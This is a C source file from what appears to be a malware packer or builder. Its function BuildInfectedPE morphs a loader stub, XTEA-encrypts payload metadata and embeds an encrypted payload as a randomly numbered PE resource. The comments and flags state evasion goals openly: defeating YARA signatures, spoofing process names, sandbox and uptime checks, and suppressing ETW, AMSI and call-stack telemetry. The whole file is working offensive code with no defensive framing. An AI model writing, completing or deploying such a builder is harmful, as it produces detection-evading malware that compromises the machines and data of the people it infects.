#include "PeBuilder.h"
#include "OpsecFlags.h"
#include "StubMorph.h"
#include "Xtea.h"
#include <stdio.h>
#include <string.h>
#include <wincrypt.h>

#pragma comment(lib, "Advapi32.lib")

BOOL ReadFileToBuffer(const char* filePath, BYTE** outBuffer, DWORD* outSize) {
    HANDLE hFile = CreateFileA(filePath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;

    DWORD fileSize = GetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE || fileSize == 0) {
        CloseHandle(hFile);
        return FALSE;
    }

    *outBuffer = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, fileSize);
    if (!*outBuffer) {
        CloseHandle(hFile);
        return FALSE;
    }

    DWORD bytesRead;
    if (!ReadFile(hFile, *outBuffer, fileSize, &bytesRead, NULL) || bytesRead != fileSize) {
        HeapFree(GetProcessHeap(), 0, *outBuffer);
        *outBuffer = NULL;
        CloseHandle(hFile);
        return FALSE;
    }

    *outSize = fileSize;
    CloseHandle(hFile);
    return TRUE;
}

BOOL WriteBufferToFile(const char* filePath, const BYTE* inBuffer, DWORD inSize) {
    HANDLE hFile = CreateFileA(filePath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return FALSE;

    DWORD bytesWritten;
    BOOL bResult = WriteFile(hFile, inBuffer, inSize, &bytesWritten, NULL);
    
    CloseHandle(hFile);
    return bResult && (bytesWritten == inSize);
}

// Modern variant - embedding Payload as a Resource (.rsrc).
// Note: Authenticode hash covers .rsrc — payload must be embedded BEFORE signing.

BOOL BuildInfectedPE(const char* stubPath, const char* outputPath,
                     const BYTE* payloadBuffer, SIZE_T payloadSize,
                     ULONG originalDecompressedSize, DWORD mutatedStubSize,
                     DWORD decodedBlobSize,
                     const DWORD key_salt[4], const BYTE dll_indices[3],
                     DWORD exportHash, const char* pExportArg,
                     const char* pSpoofExe,
                     const char* pSemaphoreName,
                     DWORD sleepFwdMs,
                     DWORD uptimeMin,
                     DWORD hammerMs,
                     DWORD opsecFlags)
{
    printf("[*] Preparing Output Image: %s\n", outputPath);

    // 1. Load stub.bin to memory so we can optionally patch it before writing.
    BYTE* pStubBuf    = NULL;
    DWORD stubBufSize = 0;
    if (!ReadFileToBuffer(stubPath, &pStubBuf, &stubBufSize)) {
        printf("[!] Error reading stub: %s  Error: %lu\n", stubPath, GetLastError());
        return FALSE;
    }

    // 2. --disable tls is a metadata flag now; the TLS callback always runs and
    //    only records detection (g_TlsDebugDetected).  No stub patching.

    // 2b. Per-build RT_RCDATA ID.  No marker patching: the Stub enumerates
    //     RT_RCDATA entries and takes the only one, so no resource ID constant
    //     exists in the stub image.
    WORD  resourceId = 101;
    {
        BYTE rnd[2] = { 0 };
        HCRYPTPROV hProv = 0;
        if (CryptAcquireContextA(&hProv, NULL, NULL, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT) &&
            CryptGenRandom(hProv, sizeof(rnd), rnd)) {
            resourceId = (WORD)(0x0100u + (((WORD)rnd[0] | ((WORD)rnd[1] << 8)) % 0x7E00u));
        } else {
            printf("[!] WARNING: CryptGenRandom failed for resource ID — falling back to 101\n");
        }
        if (hProv) CryptReleaseContext(hProv, 0);
        printf("[+] RT_RCDATA resource ID: %u (0x%04X)\n", resourceId, resourceId);
    }

    // 2c. Per-build safe PE morph (timestamp, section names, island NOPs).
    //     No marker patches exist: TLS is a runtime flag and the RT_RCDATA ID
    //     is found by enumeration, so morph has no tags to preserve.
    if (!StubMorph_Apply(pStubBuf, stubBufSize)) {
        printf("[!] WARNING: StubMorph_Apply failed — continuing with unmorphed stub\n");
    }

    // 3. Write (possibly patched) stub to output path.
    if (!WriteBufferToFile(outputPath, pStubBuf, stubBufSize)) {
        printf("[!] Error writing output file. Error: %lu\n", GetLastError());
        HeapFree(GetProcessHeap(), 0, pStubBuf);
        DeleteFileA(outputPath);   /* drop a partially written file */
        return FALSE;
    }
    HeapFree(GetProcessHeap(), 0, pStubBuf);

    // Resource layout: [entropy-shaped XTEA blob (2x decoded size)][PAYLOAD_METADATA]
    // sizeof(PAYLOAD_METADATA) = 280, verified at compile time in PeBuilder.h.
    DWORD dwPayloadSize     = (DWORD)payloadSize;
    DWORD totalResourceSize = dwPayloadSize + (DWORD)sizeof(PAYLOAD_METADATA);

    BYTE* resPayload = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, totalResourceSize);
    if (!resPayload) {
        printf("[!] Error allocating memory for resource package.\n");
        DeleteFileA(outputPath);   /* do not leave a stub-only PE behind */
        return FALSE;
    }

    // A. Entropy-shaped (encoded) XTEA blob at offset 0.
    memcpy(resPayload, payloadBuffer, payloadSize);

    // B. Fill metadata struct immediately after the blob.
    //    HeapAlloc(HEAP_ZERO_MEMORY) already zeroed the buffer — string fields
    //    (exportArg, spoof_exe) are implicitly null-terminated and zero-padded.
    PAYLOAD_METADATA* pMeta = (PAYLOAD_METADATA*)(resPayload + dwPayloadSize);

    memcpy(pMeta->key_salt, key_salt, sizeof(pMeta->key_salt));

    pMeta->dll_idx[0] = dll_indices[0];
    pMeta->dll_idx[1] = dll_indices[1];
    pMeta->dll_idx[2] = dll_indices[2];
    pMeta->pad        = 0;

    pMeta->origSize   = (DWORD)originalDecompressedSize;
    pMeta->stubSize   = mutatedStubSize;
    pMeta->blobSize   = decodedBlobSize;  /* DECODED size — Stub derives encoded = blobSize*2 */
    pMeta->exportHash = exportHash;

    if (pExportArg && *pExportArg) {
        size_t argLen = strlen(pExportArg);
        if (argLen > sizeof(pMeta->exportArg) - 1) argLen = sizeof(pMeta->exportArg) - 1;
        memcpy(pMeta->exportArg, pExportArg, argLen);
    }

    if (pSpoofExe && *pSpoofExe) {
        size_t nameLen = strlen(pSpoofExe);
        if (nameLen > sizeof(pMeta->spoof_exe) - 1) nameLen = sizeof(pMeta->spoof_exe) - 1;
        memcpy(pMeta->spoof_exe, pSpoofExe, nameLen);
    }

    if (pSemaphoreName && *pSemaphoreName) {
        size_t semLen = strlen(pSemaphoreName);
        if (semLen > sizeof(pMeta->semaphore_name) - 1) semLen = sizeof(pMeta->semaphore_name) - 1;
        memcpy(pMeta->semaphore_name, pSemaphoreName, semLen);
    }
    pMeta->sleep_fwd_ms = sleepFwdMs;
    pMeta->uptime_min   = uptimeMin;
    pMeta->hammer_ms    = hammerMs;

    // OPSEC_FLAG_NO_TLS (bit 3) is a plain runtime flag: the Stub reads it from
    // the metadata and exits via Loader_Die(45) when the callback latched a hit.
    pMeta->flags = opsecFlags;

    // Per-build magic — XOR of the four key_salt words.
    // Stub re-derives this from key_salt to locate the block.
    // No fixed value → no static YARA anchor possible.
    DWORD magic = key_salt[0] ^ key_salt[1] ^ key_salt[2] ^ key_salt[3];
    pMeta->magic = magic;

    /* Encrypt the sensitive tail (exportArg .. flags) in place.  key_salt and
     * magic stay plaintext — the Stub needs them to locate the block and derive
     * the key.  Everything else (export argument, spoofed process name, semaphore
     * name, tuning, flag bitmask) no longer appears in the file as plaintext. */
    Xtea_CryptMetadata((PBYTE)pMeta + METADATA_ENC_OFFSET, METADATA_ENC_LENGTH, key_salt);

    printf("[*] Beginning Resource Update for .rsrc injection...\n");
    printf("[*] XTEA key salt: %08X %08X %08X %08X  magic: %08X\n",
           key_salt[0], key_salt[1], key_salt[2], key_salt[3], magic);
    printf("[*] DLL preset indices: %u, %u, %u\n",
           dll_indices[0], dll_indices[1], dll_indices[2]);
    if (exportHash)
        printf("[*] DLL export hash: 0x%08X  arg: \"%s\"\n",
               exportHash, (pExportArg && *pExportArg) ? pExportArg : "(none)");
    printf("[*] OPSEC flags: 0x%08X%s%s%s%s%s%s%s%s\n", opsecFlags,
           (opsecFlags & OPSEC_FLAG_NO_ETW)          ? "  no-etw"       : "",
           (opsecFlags & OPSEC_FLAG_NO_CALLSTACK)     ? "  no-callstack" : "",
           (opsecFlags & OPSEC_FLAG_NO_PEB)           ? "  no-peb"       : "",
           (opsecFlags & OPSEC_FLAG_NO_TLS)           ? "  no-tls"       : "",
           (opsecFlags & OPSEC_FLAG_MODULE_OVERLOAD)  ? "  overload"     : "",
           (opsecFlags & OPSEC_FLAG_KEEP_ALIVE)       ? "  keep-alive"   : "",
           (opsecFlags & OPSEC_FLAG_SHOW_CONSOLE)     ? "  show-console" : "",
           (opsecFlags & PAYLOAD_FLAG_AMSI_PATCH)     ? "  amsi"         : "  no-amsi");

    // 2. Open Resource Editor
    HANDLE hUpdate = BeginUpdateResourceA(outputPath, FALSE);
    if (!hUpdate) {
        printf("[!] Failed to open executable for Resource updates. Error: %lu\n", GetLastError());
        HeapFree(GetProcessHeap(), 0, resPayload);
        DeleteFileA(outputPath);   /* stub-only artifact must not survive */
        return FALSE;
    }

    // 3. Inject the payload as RT_RCDATA under the per-build integer ID
    printf("[*] Committing %lu bytes into RT_RCDATA ID %u...\n", totalResourceSize, resourceId);
    /* (LPCSTR) cast: CharacterSet=Unicode makes RT_* expand to LPWSTR; *A APIs want LPCSTR.
     * MAKEINTRESOURCE values are integer IDs in pointer form — safe either width. */
    if (!UpdateResourceA(hUpdate, (LPCSTR)RT_RCDATA, MAKEINTRESOURCEA(resourceId),
                         MAKELANGID(LANG_NEUTRAL, SUBLANG_NEUTRAL),
                         resPayload, totalResourceSize)) {
        printf("[!] Failed to inject payload into .rsrc section. Error: %lu\n", GetLastError());
        EndUpdateResourceA(hUpdate, TRUE); // Discard
        HeapFree(GetProcessHeap(), 0, resPayload);
        DeleteFileA(outputPath);   /* stub-only artifact must not survive */
        return FALSE;
    }

    // 4. Save file
    if (!EndUpdateResourceA(hUpdate, FALSE)) {
        printf("[!] Failed to save updated executable. Error: %lu\n", GetLastError());
        HeapFree(GetProcessHeap(), 0, resPayload);
        DeleteFileA(outputPath);   /* stub-only artifact must not survive */
        return FALSE;
    }

    printf("[+] Payload seamlessly embedded into .rsrc section! Total resource size: %lu bytes\n", totalResourceSize);
    HeapFree(GetProcessHeap(), 0, resPayload);
    return TRUE;
}
